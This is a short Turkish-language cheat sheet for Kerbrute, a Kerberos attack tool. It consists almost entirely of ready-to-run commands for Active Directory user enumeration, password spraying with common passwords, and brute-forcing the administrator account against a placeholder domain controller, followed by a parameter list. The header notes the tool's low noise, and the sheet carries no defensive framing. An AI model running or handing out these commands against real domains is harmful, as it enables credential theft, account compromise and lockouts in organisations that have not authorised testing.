# =========================
# KERBRUTE KOPYA KAĞIDI
# =========================
# Araç      : Kerbrute
# Protokol  : Kerberos (TCP/88)
# Amaç      : AD Kullanıcı Tespiti, Parola Püskürtme, Sınırlı Kaba Kuvvet
# Dil       : Go
# Gürültü   : Düşük (LDAP/SMB yok)
# =========================

# -------- KULLANICI TESPİTİ --------

kerbrute userenum -d contoso.local users.txt
kerbrute userenum -d contoso.local --dc 192.168.1.10 users.txt
kerbrute userenum -d contoso.local users.txt -t 20
kerbrute userenum -d contoso.local users.txt -o valid_users.txt

kerbrute passwordspray -d contoso.local users.txt Spring2025!
kerbrute passwordspray -d contoso.local users.txt Welcome123 -t 10 --delay 200ms
kerbrute passwordspray -d contoso.local --dc 192.168.1.10 users.txt P@ssw0rd!

kerbrute passwordspray -d contoso.local users.txt Winter2024! -o valid_creds.txt
kerbrute bruteuser -d contoso.local passwords.txt administrator
kerbrute bruteuser -d contoso.local passwords.txt administrator -t 5 --delay 300ms


# -------- FAYDALI PARAMETRELER --------
# -d        : Domain adı
# --dc      : Domain Controller IP adresi
# -t        : İş parçacığı (thread) sayısı
# --delay   : İstekler arası gecikme
# -v        : Ayrıntılı (verbose) çıktı
# -o        : Çıktı dosyası
